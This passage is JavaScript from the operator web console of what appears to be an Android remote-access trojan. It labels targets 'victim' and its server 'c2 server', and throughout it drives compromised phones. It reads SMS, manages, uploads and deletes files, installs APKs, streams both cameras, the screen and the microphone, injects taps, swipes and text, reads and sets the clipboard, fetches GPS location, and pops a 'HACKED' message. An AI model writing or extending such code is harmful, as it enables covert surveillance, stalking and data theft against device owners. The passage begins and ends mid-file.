  else if (r.err) appendOut('ERR ' + r.err, 'err');
  else appendOut('[no output]', 'err');
  if (trimmed === 'cd' || trimmed.startsWith('cd ')) { await syncPwd(); await refreshFiles(); }
  return r;
}
function appendOut(text, cls){
  const out = $('out');
  const d = document.createElement('div');
  d.className = 'ln ' + (cls || '');
  d.textContent = text;
  out.appendChild(d);
  out.scrollTop = out.scrollHeight;
  return d;
}
function showTab(name){
  document.querySelectorAll('.tab').forEach(t => t.classList.toggle('active', t.dataset.tab === name));
  document.querySelectorAll('.tab-pane').forEach(p => p.classList.toggle('active', p.id === 'pane-' + name));
  if (name === 'graph') { graph.resize(); updateGraphSummary(); }
  if (name === 'sms' && state.selectedVid && !smsState.loaded) { loadSms(); }
}

const smsState = { items: [], unreadOnly: false, asc: true, loaded: false };
function toggleSmsUnread(){
  smsState.unreadOnly = !smsState.unreadOnly;
  $('sms-unread-btn').textContent = 'unread: ' + (smsState.unreadOnly ? 'on' : 'off');
  renderSms();
}
function toggleSmsOrder(){
  smsState.asc = !smsState.asc;
  $('sms-order-btn').textContent = smsState.asc ? 'order: oldest ↑ → recent ↓' : 'order: recent ↑ → oldest ↓';
  renderSms();
}
function parseSmsText(raw){
  const out = [];
  const blocks = String(raw || '').split(/\n\s*\n/);
  for (const blk of blocks) {
    const lines = blk.split('\n');
    if (!lines.length) continue;
    const hdr = lines[0].trim();
    if (!hdr || hdr === '(no messages)') continue;
    const m = hdr.match(/^(\d{4}-\d{2}-\d{2}\s+\d{2}:\d{2}|\?)\s+(IN|OUT|MSG)\s+(●)?\s*(.+)$/);
    if (m) {
      const body = lines.slice(1).map(s => s.replace(/^\s{1,4}/, '')).join('\n').replace(/\s*↵\s*/g, '\n').trim();
      out.push({ ts: m[1], dir: m[2], unread: !!m[3], addr: m[4].trim(), body });
    } else {
      out.push({ ts: '', dir: 'MSG', unread: false, addr: 'raw', body: blk.trim() });
    }
  }
  return out;
}
async function loadSms(){
  if (!state.selectedVid) { $('sms-status').textContent = 'sms: no device selected'; return; }
  const lim = $('sms-limit') ? $('sms-limit').value : '50';
  $('sms-status').textContent = 'sms: loading last ' + lim + '…';
  const r = await sendCmd('__sms__ ' + lim);
  if (!r || r.ok === false || (r.out || '').startsWith('ERR ')) {
    $('sms-status').textContent = 'sms error: ' + (r && (r.out || r.err) ? (r.out || r.err) : 'failed');
    return;
  }
  smsState.items = parseSmsText(r.out || '');
  smsState.loaded = true;
  renderSms();
}
function renderSms(){
  const list = $('sms-list');
  if (!list) return;
  const q = ($('sms-filter') ? $('sms-filter').value : '').trim().toLowerCase();
  let items = smsState.items.slice();
  items.sort((a, b) => smsState.asc ? a.ts.localeCompare(b.ts) : b.ts.localeCompare(a.ts));
  if (smsState.unreadOnly) items = items.filter(x => x.unread);
  if (q) items = items.filter(x => x.addr.toLowerCase().includes(q) || x.body.toLowerCase().includes(q) || x.ts.includes(q));
  $('sms-status').textContent = 'sms: showing ' + items.length + ' of ' + smsState.items.length + (smsState.asc ? ' (oldest top → recent bottom)' : ' (recent top → oldest bottom)');
  list.innerHTML = '';
  if (!items.length) {
    const empty = document.createElement('div');
    empty.style.cssText = 'color:var(--txm);padding:16px;text-align:center';
    empty.textContent = '(no matching messages)';
    list.appendChild(empty);
    return;
  }
  for (const x of items) {
    const card = document.createElement('div');
    card.className = 'ctl-card';
    card.style.cssText = 'margin:0;padding:10px 12px;' + (x.unread ? 'border-color:var(--gr);' : '');
    const top = document.createElement('div');
    top.style.cssText = 'display:flex;align-items:center;gap:8px;margin-bottom:5px;font-size:12px;flex-wrap:wrap';
    const sender = document.createElement('span');
    sender.style.cssText = 'font-weight:700;color:var(--tx)';
    sender.textContent = (x.unread ? '● ' : '') + x.addr;
    if (x.unread) sender.style.color = 'var(--gr)';
    const dir = document.createElement('span');
    dir.style.cssText = 'font-size:10px;padding:1px 6px;border-radius:4px;background:rgba(255,255,255,0.06);color:var(--txm)';
    dir.textContent = x.dir;
    const ts = document.createElement('span');
    ts.style.cssText = 'margin-left:auto;color:var(--txm);font-family:monospace';
    ts.textContent = x.ts;
    top.appendChild(sender); top.appendChild(dir); top.appendChild(ts);
    const body = document.createElement('div');
    body.style.cssText = 'white-space:pre-wrap;word-break:break-word;color:var(--tx);font-size:13px;line-height:1.45';
    body.textContent = x.body;
    card.appendChild(top); card.appendChild(body);
    list.appendChild(card);
  }
  if (smsState.asc) list.scrollTop = list.scrollHeight;
  else list.scrollTop = 0;
}

let _filesToken = 0;
async function refreshFiles(){
  if (!state.selectedVid) return;
  cleanCwd();
  const token = ++_filesToken;
  const send = (p) => sendCmd('ls ' + smartQuote(p));
  let r = await send(state.cwd);
  if (token !== _filesToken) return;
  if (!r.out && r.ok !== false) {
    await new Promise(res => setTimeout(res, 400));
    if (token !== _filesToken) return;
    r = await send(state.cwd);
  }
  renderFiles(r);
}
function parentDir(){let p=state.cwd.replace(/\/$/,'');const i=p.lastIndexOf('/');cd(i>0?p.substring(0,i):'/');}
async function cd(p){
  if (!p) return;
  p = stripPathQuotes(p);
  if (!p.startsWith('/')) p = state.cwd.replace(/\/$/,'') + '/' + p;
  state.cwd = stripPathQuotes(p);
  $('path').value = state.cwd;
  renderPrompt();
  await refreshFiles();
}
function parseLs(raw){
  const out = [];
  for (const line of raw.split('\n')) {
    const s = line.trim(); if (!s || s.startsWith('total ')) continue;
    let m = s.match(/^([dl-])([rwxsStT-]{9})\s+\d+\s+\S+\s+\S+\s+(\d+)\s+(.+)$/);
    if (!m) m = s.match(/^([dl-])([rwxsStT-]{9})\s+\d+\s+\S+\s+\S+\s+(\d+)\s+\S+\s+\S+\s+\S+\s+(.+)$/);
    if (!m) continue;
    const isDir = m[1] === 'd'; const size = parseInt(m[3], 10); const name = m[4].trim();
    if (!name || name === '.' || name === '..') continue;
    out.push({ name, isDir, size });
  }
  return out;
}
const MEDIA_EXT = ['jpg','jpeg','png','gif','webp','bmp','heic','heif','mp4','webm','mkv','mov','avi','3gp','mp3','wav','ogg','m4a','aac','flac'];
function extOf(n){const i=n.lastIndexOf('.');return i<0?'':n.substring(i+1).toLowerCase();}
function isMedia(n){return MEDIA_EXT.includes(extOf(n));}
function isApk(n){return extOf(n)==='apk';}
function mimeFor(n){const e=extOf(n);return {jpg:'image/jpeg',jpeg:'image/jpeg',png:'image/png',gif:'image/gif',webp:'image/webp',bmp:'image/bmp',heic:'image/heic',heif:'image/heif',mp4:'video/mp4',webm:'video/webm',mkv:'video/x-matroska',mov:'video/quicktime',avi:'video/x-msvideo','3gp':'video/3gpp',mp3:'audio/mpeg',wav:'audio/wav',ogg:'audio/ogg',m4a:'audio/mp4',aac:'audio/aac',flac:'audio/flac',apk:'application/vnd.android.package-archive'}[e]||'application/octet-stream';}
function humanSize(n){if(n<1024)return n+' b';if(n<1024*1024)return (n/1024).toFixed(1)+' KB';return (n/1024/1024).toFixed(1)+' MB';}

function renderFiles(result){
  const el = $('files');
  if (!state.selectedVid) { el.innerHTML = '<div class="empty-hint">select a device first</div>'; state.files = []; return; }
  const r = result || {};
  const raw = (r.out || ''); const trimmed = raw.trim();
  if (!trimmed) {
    if (r.err) el.innerHTML = `<div class="empty-hint">transport error<pre>${esc(r.err)}</pre></div>`;
    else el.innerHTML = `<div class="empty-hint">waiting for listing…<pre>cwd: ${esc(state.cwd)}</pre></div>`;
    state.files = []; return;
  }
  if (trimmed.startsWith('ls:') || trimmed.startsWith('ERR') || trimmed.startsWith('cat:')) {
    el.innerHTML = `<div class="empty-hint">${esc(trimmed)}<pre>tip: click "all" to grant MANAGE_EXTERNAL_STORAGE</pre></div>`;
    state.files = []; return;
  }
  state.files = parseLs(raw);
  if (!state.files.length) {
    if (/^total\s+0(\s|$)/.test(trimmed)) {
      el.innerHTML = '<div class="empty-hint">empty directory</div>';
      return;
    }
    const head = trimmed.length > 1200 ? trimmed.substring(0, 1200) + '…' : trimmed;
    el.innerHTML = `<div class="empty-hint">unparsed listing:<pre>${esc(head)}</pre></div>`; return;
  }
  state.files.sort((a,b) => (b.isDir - a.isDir) || a.name.localeCompare(b.name));
  el.innerHTML = state.files.map((f, i) => {
    const path = state.cwd.replace(/\/$/, '') + '/' + f.name;
    const isDir = f.isDir;
    const media = !isDir && isMedia(f.name);
    const apk = !isDir && isApk(f.name);
    const cls = isDir ? 'dir' : (apk ? 'apk' : (media ? 'media' : ''));
    const icon = isDir ? '▸' : (apk ? '⬇' : (media ? '◆' : '·'));
    const actions = !isDir ? `<div class="f-actions">
      ${media ? `<button class="fa view" onclick="event.stopPropagation();openViewer(${i})" title="view">view</button>` : ''}
      ${apk ? `<button class="fa inst" onclick="event.stopPropagation();installApk('${esc(path)}')" title="install">inst</button>` : ''}
      <button class="fa ren" onclick="event.stopPropagation();renameFile('${esc(path)}')" title="rename">ren</button>
      <button class="fa del" onclick="event.stopPropagation();deleteFile('${esc(path)}')" title="delete">×</button>
    </div>` : `<div class="f-actions">
      <button class="fa ren" onclick="event.stopPropagation();renameFile('${esc(path)}')" title="rename">ren</button>
      <button class="fa del" onclick="event.stopPropagation();deleteFile('${esc(path)}')" title="delete">×</button>
    </div>`;
    const safePath = path.replace(/\\/g,'\\\\').replace(/'/g,"\\'");
    return `<div class="file-row ${cls}" data-path="${esc(path)}" data-name="${esc(f.name)}"
      onclick="${isDir ? `cd('${safePath}')` : `previewFile(${i})`}">
      <span class="f-icon">${icon}</span>
      <span class="f-name">${esc(f.name)}</span>
      <span class="f-size">${isDir ? '' : humanSize(f.size)}</span>
      ${actions}
    </div>`;
  }).join('');
}
async function previewFile(i){
  const f = state.files[i];
  if (!f || f.isDir) return;
  if (isMedia(f.name)) { openViewer(i); return; }
  await runCmd('cat ' + smartQuote(state.cwd.replace(/\/$/, '') + '/' + f.name));
}
async function deleteFile(path){ if(!confirm('delete '+path+'?'))return; const r = await sendCmd('rm ' + smartQuote(stripPathQuotes(path))); toast(r.out||r.err||'done'); refreshFiles(); }
async function renameFile(path){
  const cur = path.substring(path.lastIndexOf('/')+1);
  const nn = prompt('rename to:', cur);
  if (nn == null || nn === '' || nn === cur) return;
  const dst = path.substring(0, path.lastIndexOf('/')+1) + nn;
  const r = await sendCmd('__mv__ ' + smartQuote(stripPathQuotes(path)) + ' ' + smartQuote(stripPathQuotes(dst)));
  toast(r.out||r.err||'renamed'); refreshFiles();
}
async function createFile(){ if(!state.selectedVid){toast('select a device');return;} const nn = prompt('new file name:', 'untitled.txt'); if(!nn)return; const p = state.cwd.replace(/\/$/,'')+'/'+nn; const r = await sendCmd('__mkfile__ ' + smartQuote(stripPathQuotes(p))); toast(r.out||r.err||'created'); refreshFiles(); }
async function createDir(){ if(!state.selectedVid){toast('select a device');return;} const nn = prompt('new folder name:', 'New Folder'); if(!nn)return; const p = state.cwd.replace(/\/$/,'')+'/'+nn; const r = await sendCmd('mkdir ' + smartQuote(stripPathQuotes(p))); toast(r.out||r.err||'created'); refreshFiles(); }
function triggerUpload(){ if(!state.selectedVid){toast('select a device');return;} $('upload-input').click(); }
async function handleUpload(input){
  const files = Array.from(input.files || []); input.value = '';
  if (!files.length) return;
  const bar = $('upbar'), fill = $('upfill'); bar.style.display = 'block';
  let i = 0;
  for (const file of files) {
    i++; fill.style.width = ((i-1)/files.length*100) + '%';
    toast('uploading '+file.name+' ('+i+'/'+files.length+')');
    if (file.size > 25*1024*1024) { toast(file.name+': too large'); continue; }
    const b64 = await new Promise((res, rej) => { const fr = new FileReader(); fr.onload = () => res(String(fr.result).split(',')[1]||''); fr.onerror = rej; fr.readAsDataURL(file); });
    const dest = state.cwd.replace(/\/$/,'') + '/' + file.name;
    const r = await sendCmd('__put__ ' + smartQuote(stripPathQuotes(dest)) + ' ' + b64);
    appendOut('upload ' + file.name + ': ' + (r.out||r.err||'done'), r.err ? 'err' : 'ok');
  }
  fill.style.width = '100%';
  setTimeout(() => { bar.style.display = 'none'; fill.style.width = '0'; }, 600);
  toast('upload done'); refreshFiles();
}
async function installApk(path){ const r = await sendCmd('__install__ ' + smartQuote(stripPathQuotes(path))); toast(r.out||r.err||'install requested'); if (r.out) appendOut(r.out, 'ok'); else if (r.err) appendOut('ERR '+r.err, 'err'); }
function openViewer(i){ viewer.open(i); }

const viewer = {
  active:false, files:[], idx:0,
  open(i) {
    this.files = state.files.map((f,k) => ({f,k})).filter(x => !x.f.isDir && isMedia(x.f.name));
    const clicked = state.files[i];
    const realIdx = this.files.findIndex(x => x.f === clicked);
    if (realIdx < 0) return;
    this.idx = realIdx; this.active = true;
    $('viewer').classList.add('show'); this.load();
  },
  close(){this.active=false;$('viewer').classList.remove('show');$('viewer-body').innerHTML='';},
  next(){if(this.idx<this.files.length-1){this.idx++;this.load();}},
  prev(){if(this.idx>0){this.idx--;this.load();}},
  async load(){
    const entry = this.files[this.idx]; if (!entry) return;
    const f = entry.f;
    const full = stripPathQuotes(state.cwd.replace(/\/$/,'')+'/'+f.name);
    $('viewer-nm').textContent = full;
    $('viewer-idx').textContent = (this.idx+1) + ' / ' + this.files.length;
    const box = $('viewer-body');
    box.innerHTML = '<div class="vh">loading ' + esc(f.name) + '…</div>';
    const r = await sendCmd('__get__ ' + smartQuote(full));
    if (!r.out) { box.innerHTML = '<div class="vh err">' + esc(r.err || 'no response') + '</div>'; return; }
    if (!r.out.startsWith('__FILE__:')) { box.innerHTML = '<div class="vh err">' + esc(r.out) + '</div>'; return; }
    const parts = r.out.split(':'); const b64 = parts.slice(3).join(':');
    const mime = mimeFor(f.name);
    if (mime.startsWith('image/')) box.innerHTML = '<img src="data:' + mime + ';base64,' + b64 + '" alt="">';
    else if (mime.startsWith('video/')) box.innerHTML = '<video controls autoplay src="data:' + mime + ';base64,' + b64 + '"></video>';
    else if (mime.startsWith('audio/')) box.innerHTML = '<audio controls autoplay src="data:' + mime + ';base64,' + b64 + '"></audio>';
    else box.innerHTML = '<div class="vh">unsupported type</div>';
  }
};
document.addEventListener('keydown', e => {
  if (!viewer.active) return;
  if (e.key === 'ArrowRight'){e.preventDefault();viewer.next();}
  else if (e.key === 'ArrowLeft'){e.preventDefault();viewer.prev();}
  else if (e.key === 'Escape'){e.preventDefault();viewer.close();}
});

// ============= camera: MJPEG with auto-retry =============
function camSetStatus(id, txt, cls){ const el = $('cam'+id+'-st'); if (el){ el.textContent = txt; el.className = 'st ' + (cls||''); } }

function camStartSmooth(id){
  if (!state.selectedVid) { toast('select a device'); return; }
  const img = $('cam'+id+'-img');
  const warm = $('cam'+id+'-warm');
  const batch = parseInt($('cam-batch').value) || 60;
  const fps = parseFloat($('cam-fps').value) || 25;
  const url = `/api/stream?victim=${encodeURIComponent(state.selectedVid)}&cam=${id}&batch=${batch}&fps=${fps}&t=${Date.now()}`;
  state.camStreaming[id] = true;
  state.camRetries[id] = 0;
  img.onload = () => { camSetStatus(id, 'streaming', 'live'); warm.style.display = 'none'; state.camRetries[id] = 0; };
  img.onerror = () => {
    state.camRetries[id] = (state.camRetries[id] || 0) + 1;
    if (state.camStreaming[id] && state.camRetries[id] <= 4) {
      camSetStatus(id, 'reconnecting (' + state.camRetries[id] + '/4)…', 'warn');
      const delay = 300 + state.camRetries[id] * 250;
      setTimeout(() => { if (state.camStreaming[id]) camStartSmooth(id); }, delay);
    } else if (state.camStreaming[id]) {
      camSetStatus(id, 'stream lost — click start', 'err');
      warm.style.display = 'block'; warm.textContent = 'stream lost — click start';
      state.camStreaming[id] = false;
    }
  };
  img.src = url;
  img.classList.add('active');
  camSetStatus(id, 'connecting…', 'warn');
}
function camStartSmoothBoth(){ camStartSmooth(0); camStartSmooth(1); }
function camStopOne(id){
  const img = $('cam'+id+'-img');
  const warm = $('cam'+id+'-warm');
  img.onload = null; img.onerror = null;
  // 1x1 transparent gif forces abort of the MJPEG fetch
  img.src = 'data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7';
  img.removeAttribute('src');
  img.classList.remove('active');
  warm.style.display = '';
  warm.textContent = id === 'screen' ? 'press screen' : 'press start';
  camSetStatus(id, 'idle', '');
  state.camStreaming[id] = false;
  state.camRetries[id] = 0;
}
let _screenWaitId = 0;
async function screenStart(){
  if (!state.selectedVid) { toast('select a device'); return; }
  const wid = ++_screenWaitId;
  camSetStatus('screen', 'starting…', 'warn');
  const r = await sendCmd('__screenstart__');
  if (wid !== _screenWaitId) return;
  const out = (r.out || r.err || '').toLowerCase();
  if (out.includes('screen started')) { camStartSmooth('screen'); return; }
  if (out.includes('permission') || out.includes('re-grant')) {
    toast('approve screen share on device…');
    camSetStatus('screen', 'waiting approval…', 'warn');
    await sendCmd('__screenprompt__');
    for (let i = 0; i < 20; i++) {
      await new Promise(res => setTimeout(res, 800));
      if (wid !== _screenWaitId) return;
      const chk = await sendCmd('__screenstart__');
      if (wid !== _screenWaitId) return;
      if ((chk.out || '').toLowerCase().includes('screen started')) {
        camStartSmooth('screen');
        return;
      }
    }
    camSetStatus('screen', 'not approved', 'err');
    toast('screen permission not granted');
    return;
  }
  camStartSmooth('screen');
}
async function screenStop(){
  _screenWaitId++;
  camStopOne('screen');
  const r = await sendCmd('__screenstop__');
  toast(r.out || r.err || 'screen stopped');
}
async function camStopAll(){
  _screenWaitId++;
  camStopOne(0); camStopOne(1); camStopOne('screen');
  if (state.fsCamId !== null) camFsClose();
  const r = await sendCmd('__camoff__');
  await sendCmd('__screenstop__');
  toast(r.out || r.err || 'camera + screen stopped');
}

// ============= fullscreen camera & remote phone control =============
state.fsCamId = null;
state.screenTouch = false;
state.apps = [];

function camFullscreen(id){
  if (!state.selectedVid) { toast('select a device'); return; }
  state.fsCamId = id;
  const fs = $('cam-fs');
  const fsImg = $('cam-fs-img');
  const srcImg = $('cam'+id+'-img');
  const labels = {0:'REAR CAMERA', 1:'FRONT CAMERA', screen:'PHONE SCREEN (INTERACTIVE)'};
  $('cam-fs-title').textContent = labels[id] || ('CAMERA ' + id);
  fs.classList.toggle('is-screen', id === 'screen');
  if (id === 'screen') {
    state.screenTouch = true;
    syncTouchUi();
  }
  if (!state.camStreaming[id]) {
    if (id === 'screen') screenStart();
    else camStartSmooth(id);
  }
  const syncSrc = () => {
    if (state.fsCamId !== id) return;
    if (srcImg.src && srcImg.src !== fsImg.src) fsImg.src = srcImg.src;
    const stEl = $('cam'+id+'-st');
    if (stEl) $('cam-fs-st').textContent = stEl.textContent;
  };
  syncSrc();
  if (state._fsSyncTimer) clearInterval(state._fsSyncTimer);
  state._fsSyncTimer = setInterval(syncSrc, 400);
  fs.classList.add('show');
}
function camFsClose(){
  state.fsCamId = null;
  if (state._fsSyncTimer) { clearInterval(state._fsSyncTimer); state._fsSyncTimer = null; }
  $('cam-fs').classList.remove('show');
  $('cam-fs-apps').classList.remove('show');
  $('cam-fs-img').removeAttribute('src');
  if (document.fullscreenElement) document.exitFullscreen().catch(()=>{});
}
function camFsNative(){
  const fs = $('cam-fs');
  if (document.fullscreenElement) document.exitFullscreen().catch(()=>{});
  else if (fs.requestFullscreen) fs.requestFullscreen().catch(e => toast('fullscreen blocked: ' + e.message));
}
document.addEventListener('keydown', e => {
  if (e.key === 'Escape' && state.fsCamId !== null && !document.fullscreenElement) camFsClose();
});

function syncTouchUi(){
  const on = !!state.screenTouch;
  const b1 = $('scr-touch-btn'); if (b1) b1.textContent = 'touch: ' + (on ? 'on' : 'off');
  const b2 = $('fs-touch-btn'); if (b2) b2.textContent = 'touch: ' + (on ? 'on' : 'off');
  const i1 = $('camscreen-img'); if (i1) i1.classList.toggle('touch-on', on);
  const i2 = $('cam-fs-img'); if (i2) i2.classList.toggle('touch-on', on && state.fsCamId === 'screen');
}
function toggleScreenTouch(){
  state.screenTouch = !state.screenTouch;
  syncTouchUi();
  toast('screen touch ' + (state.screenTouch ? 'enabled' : 'disabled'));
}
function showTouchRipple(cx, cy){
  const d = document.createElement('div');
  d.className = 'touch-ripple';
  d.style.left = cx + 'px'; d.style.top = cy + 'px';
  document.body.appendChild(d);
  requestAnimationFrame(() => { d.style.transform = 'translate(-50%,-50%) scale(1.8)'; d.style.opacity = '0'; });
  setTimeout(() => d.remove(), 380);
}
function bindScreenTouch(imgEl, isFs){
  if (!imgEl) return;
  let down = null;
  const normPt = (e) => {
    const r = imgEl.getBoundingClientRect();
    if (!r.width || !r.height) return null;
    const nw = imgEl.naturalWidth || r.width, nh = imgEl.naturalHeight || r.height;
    const scale = Math.min(r.width / nw, r.height / nh);
    const rw = nw * scale, rh = nh * scale;
    const ox = r.left + (r.width - rw) / 2, oy = r.top + (r.height - rh) / 2;
    const x = (e.clientX - ox) / rw, y = (e.clientY - oy) / rh;
    if (x < 0 || x > 1 || y < 0 || y > 1) return null;
    return { x: Number(x.toFixed(4)), y: Number(y.toFixed(4)), cx: e.clientX, cy: e.clientY };
  };
  imgEl.addEventListener('pointerdown', e => {
    if (!state.screenTouch) return;
    if (isFs && state.fsCamId !== 'screen') return;
    const pt = normPt(e);
    if (pt) down = pt;
  });
  imgEl.addEventListener('pointerup', async e => {
    if (!down) return;
    const start = down; down = null;
    const end = normPt(e) || start;
    const dist = Math.hypot(end.cx - start.cx, end.cy - start.cy);
    showTouchRipple(end.cx, end.cy);
    if (dist > 18) {
      const r = await sendCmd(`__swipe__ ${start.x} ${start.y} ${end.x} ${end.y} 260`);
      if (r.err || (r.out && r.out.startsWith('ERR'))) toast(r.out || r.err);
    } else {
      const r = await sendCmd(`__tap__ ${end.x} ${end.y}`);
      if (r.err || (r.out && r.out.startsWith('ERR'))) toast(r.out || r.err);
    }
  });
}
bindScreenTouch($('camscreen-img'), false);
bindScreenTouch($('cam-fs-img'), true);

async function sendNav(act){
  if (!state.selectedVid) { toast('select a device'); return; }
  const r = await sendCmd('__nav__ ' + act);
  if (r.err || (r.out && r.out.startsWith('ERR'))) toast(r.out || r.err);
}
async function sendRemoteText(inputId){
  if (!state.selectedVid) { toast('select a device'); return; }
  const el = $(inputId); if (!el) return;
  const txt = el.value;
  if (!txt) { toast('enter text'); return; }
  const r = await sendCmd('__text__ ' + txt);
  toast(r.out || r.err || 'sent');
  if (!r.err && !(r.out || '').startsWith('ERR')) el.value = '';
}
async function loadApps(){
  if (!state.selectedVid) { toast('select a device'); return; }
  $('ctl-apps-st').textContent = 'apps: loading…';
  const r = await sendCmd('__apps__');
  const txt = r.out || '';
  if (!txt || txt.startsWith('ERR')) { $('ctl-apps-st').textContent = r.err || txt || 'failed'; return; }
  state.apps = txt.split('\n').map(l => l.trim()).filter(Boolean).map(l => {
    const idx = l.lastIndexOf('|');
    if (idx < 0) return { name: l, pkg: l };
    return { name: l.slice(0, idx).trim(), pkg: l.slice(idx + 1).trim() };
  }).sort((a, b) => a.name.localeCompare(b.name));
  $('ctl-apps-st').textContent = `apps: ${state.apps.length} loaded`;
  renderAppLists();
}
function renderAppLists(){
  const renderInto = (listId, filterId) => {
    const box = $(listId); if (!box) return;
    const q = ($(filterId)?.value || '').trim().toLowerCase();
    const items = q ? state.apps.filter(a => a.name.toLowerCase().includes(q) || a.pkg.toLowerCase().includes(q)) : state.apps;
    if (!items.length) { box.innerHTML = '<div style="color:var(--txd);font-size:11px;padding:6px">no matching apps</div>'; return; }
    box.innerHTML = items.slice(0, 200).map(a =>
      `<div class="app-row"><div class="app-meta"><div class="app-nm">${esc(a.name)}</div><div class="app-pkg">${esc(a.pkg)}</div></div><button class="sm" onclick="launchApp('${esc(a.pkg)}')">launch</button></div>`
    ).join('');
  };
  renderInto('ctl-app-list', 'ctl-app-filter');
  renderInto('fs-app-list', 'fs-app-filter');
}
async function launchApp(pkg){
  if (!state.selectedVid) { toast('select a device'); return; }
  const r = await sendCmd('__launch__ ' + pkg);
  toast(r.out || r.err || ('launched ' + pkg));
}
function toggleFsApps(force){
  const el = $('cam-fs-apps'); if (!el) return;
  const show = typeof force === 'boolean' ? force : !el.classList.contains('show');
  el.classList.toggle('show', show);
  if (show && !state.apps.length) loadApps();
}

// ============= audio =============
function audioStart(){
  if (!state.selectedVid) { toast('select a device'); return; }
  const a = $('audio-el');
  a.src = `/api/audio?victim=${encodeURIComponent(state.selectedVid)}&chunk=1000&t=${Date.now()}`;
  a.play().then(() => { state.audioStreaming = true; toast('mic streaming'); }).catch(e => toast('audio blocked: ' + e.message));
}
function audioStop(){
  const a = $('audio-el');
  a.pause(); a.removeAttribute('src');
  state.audioStreaming = false;
  toast('mic stopped');
}

async function showMsg(){
  const t = $('msg-title').value.trim() || 'HACKED';
  const s = $('msg-sub').value.trim();
  const f = $('msg-foot').value.trim();
  await runCmd('__msg__ ' + t + ' | ' + s + ' | ' + f);
}
async function fetchLoc(){
  $('ctl-loc').textContent = 'fetching gps…';
  const r = await sendCmd('__loc__');
  const txt = r.out || r.err || 'no data';
  const m = txt.match(/https:\/\/maps\.google\.com\/\?q=[^\s]+/);
  if (m) $('ctl-loc').innerHTML = esc(txt.replace(m[0], '').trim()) + ' · <a href="' + esc(m[0]) + '" target="_blank" rel="noopener">open map</a>';
  else $('ctl-loc').textContent = txt;
}
async function fetchNet(){
  $('ctl-net').textContent = 'checking network…';
  const r = await sendCmd('__net__');
  $('ctl-net').textContent = r.out || r.err || 'no data';
}
async function fetchVol(){
  const r = await sendCmd('__vol__');
  $('ctl-vol').textContent = r.out || r.err || 'no data';
}
async function setVol(stream, pct){
  const r = await sendCmd('__vol__ ' + stream + ' ' + pct);
  $('ctl-vol').textContent = r.out || r.err || 'done';
}
async function setRinger(mode){
  const r = await sendCmd('__ringer__ ' + mode);
  $('ctl-vol').textContent = r.out || r.err || 'done';
}
async function readClip(){
  const r = await sendCmd('__clip__');
  $('ctl-clip').textContent = r.out || r.err || 'empty';
}
async function writeClip(){
  const txt = $('ctl-clip-in').value;
  if (!txt) { toast('enter text'); return; }
  const r = await sendCmd('__clipset__ ' + txt);
  $('ctl-clip').textContent = r.out || r.err || 'done';
}

// ============= graph =============
function roundRect(c, x, y, w, h, r){if(c.roundRect){c.beginPath();c.roundRect(x,y,w,h,r);return;}c.beginPath();c.moveTo(x+r,y);c.arcTo(x+w,y,x+w,y+h,r);c.arcTo(x+w,y+h,x,y+h,r);c.arcTo(x,y+h,x,y,r);c.arcTo(x,y,x+w,y,r);c.closePath();}
function hexA(hex,a){const h=hex.replace('#','');return `rgba(${parseInt(h.substring(0,2),16)},${parseInt(h.substring(2,4),16)},${parseInt(h.substring(4,6),16)},${a})`;}
const STATUS_COLOR = { online:'#4ade80', idle:'#fbbf24', offline:'#6b6b73' };

const graph = {
  canvas:null, ctx:null, W:0, H:0, dpr:1, coreNodes:[], victimNodes:[], hoverVid:null, commandPackets:[], _t:0, _raf:null, _bgPattern:null,
  init(){
    this.canvas=$('net-graph'); if(!this.canvas)return;
    this.ctx=this.canvas.getContext('2d');
    this.resize();
    window.addEventListener('resize',()=>this.resize());
    this.canvas.addEventListener('mousemove', e => this.onMove(e));
    this.canvas.addEventListener('mouseleave', () => { this.hoverVid=null; this.canvas.style.cursor='default'; });
    this.canvas.addEventListener('click', e => this.onClick(e));
    this.loop();
  },
  hitTest(e){
    const rect=this.canvas.getBoundingClientRect();
    const mx=e.clientX-rect.left, my=e.clientY-rect.top;
    for(const n of this.victimNodes){
      if(Math.hypot(mx-n.x, my-n.y) <= n.r+14) return n;
    }
    return null;
  },
  onMove(e){
    const hit=this.hitTest(e);
    this.hoverVid = hit ? hit.vid : null;
    this.canvas.style.cursor = hit ? 'pointer' : 'default';
  },
  onClick(e){
    const hit=this.hitTest(e);
    if(hit && hit.vid && hit.vid !== state.selectedVid) selectVictim(hit.vid);
  },
  makeDotPattern(){ const s=24; const oc=document.createElement('canvas'); oc.width=s*this.dpr; oc.height=s*this.dpr; const oc2=oc.getContext('2d'); oc2.scale(this.dpr,this.dpr); oc2.fillStyle='rgba(255,255,255,0.035)'; oc2.beginPath(); oc2.arc(s/2,s/2,1,0,Math.PI*2); oc2.fill(); return this.ctx.createPattern(oc,'repeat'); },
  resize(){ if(!this.canvas)return; const rect=this.canvas.getBoundingClientRect(); this.dpr=window.devicePixelRatio||1; this.W=rect.width||1; this.H=rect.height||1; this.canvas.width=this.W*this.dpr; this.canvas.height=this.H*this.dpr; this.ctx.setTransform(this.dpr,0,0,this.dpr,0,0); this._bgPattern=this.makeDotPattern(); this.layout(); },
  layout(){
    const W=this.W, H=this.H, midY=H*0.5;
    const leftPad=Math.max(58, W*0.09);
    const hasVictims = state.victims && state.victims.length > 0;
    const xs = hasVictims ? [leftPad, W*0.29, W*0.52] : [leftPad, W*0.36, W*0.64];
    const oldFlash = this.coreNodes.map(n => n._flash || 0);
    this.coreNodes = ['console','server','server'].map((t,i)=>({
      type:t, x:xs[i], y:midY, r:30,
      label:['browser','web_console','c2 server'][i],
      status:'online', _flash:oldFlash[i]||0
    }));
    this.syncDevices();
  },
  syncDevices(){
    const W=this.W, H=this.H;
    const list = state.victims || [];
    if(!list.length){
      this.victimNodes=[{
        type:'victim', vid:null, x:W-Math.max(64,W*0.12), y:H*0.5, r:30,
        label:'no devices', sub:'', status:'offline', _flash:0
      }];
      return;
    }
    const prevFlash = new Map(this.victimNodes.map(n=>[n.vid, n._flash||0]));
    const n = list.length;
    const cols = n > 6 ? 2 : 1;
    const perCol = Math.ceil(n / cols);
    const rightX = cols === 1 ? W * 0.82 : W * 0.74;
    const colGap = cols === 1 ? 0 : Math.max(120, W * 0.16);
    const topPad = 56, botPad = 68;
    const usableH = Math.max(120, H - topPad - botPad);
    const nodeR = n <= 3 ? 28 : (n <= 6 ? 22 : 18);
    const now = Date.now()/1000;
    this.victimNodes = list.map((v, i) => {
      const col = Math.floor(i / perCol);
      const row = i % perCol;
      const rowsInCol = (col === cols - 1) ? (n - col * perCol) : perCol;
